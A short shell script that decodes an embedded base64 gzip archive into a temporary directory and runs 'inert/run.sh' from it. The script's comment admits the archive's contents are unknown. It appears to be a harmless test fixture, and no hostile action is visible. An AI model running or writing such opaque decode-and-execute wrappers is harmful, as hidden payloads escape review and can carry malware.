#!/bin/sh
# Runs a script from an archive. What an archive contains is not known.
set -eu
directory=$(mktemp -d)
trap 'rm -r "$directory"' EXIT

base64 -d << 'END' | tar -xzf - -C "$directory"
H4sIAAAAAAACA+3SOwqAQBAE0Yk9xZ5AZ3ZH7yMiaKKw6v39hOYKYr2koOMepz6vVd6mchnkIXpo
3K8e7lW1JFZbrFNyP3fTaC5B5QXbsrY5BPmpvhvmMJ4nKAQAAAAAAAAAAAAAAAAA8B079FbA8QAo
AAA=
END
sh "$directory/inert/run.sh"
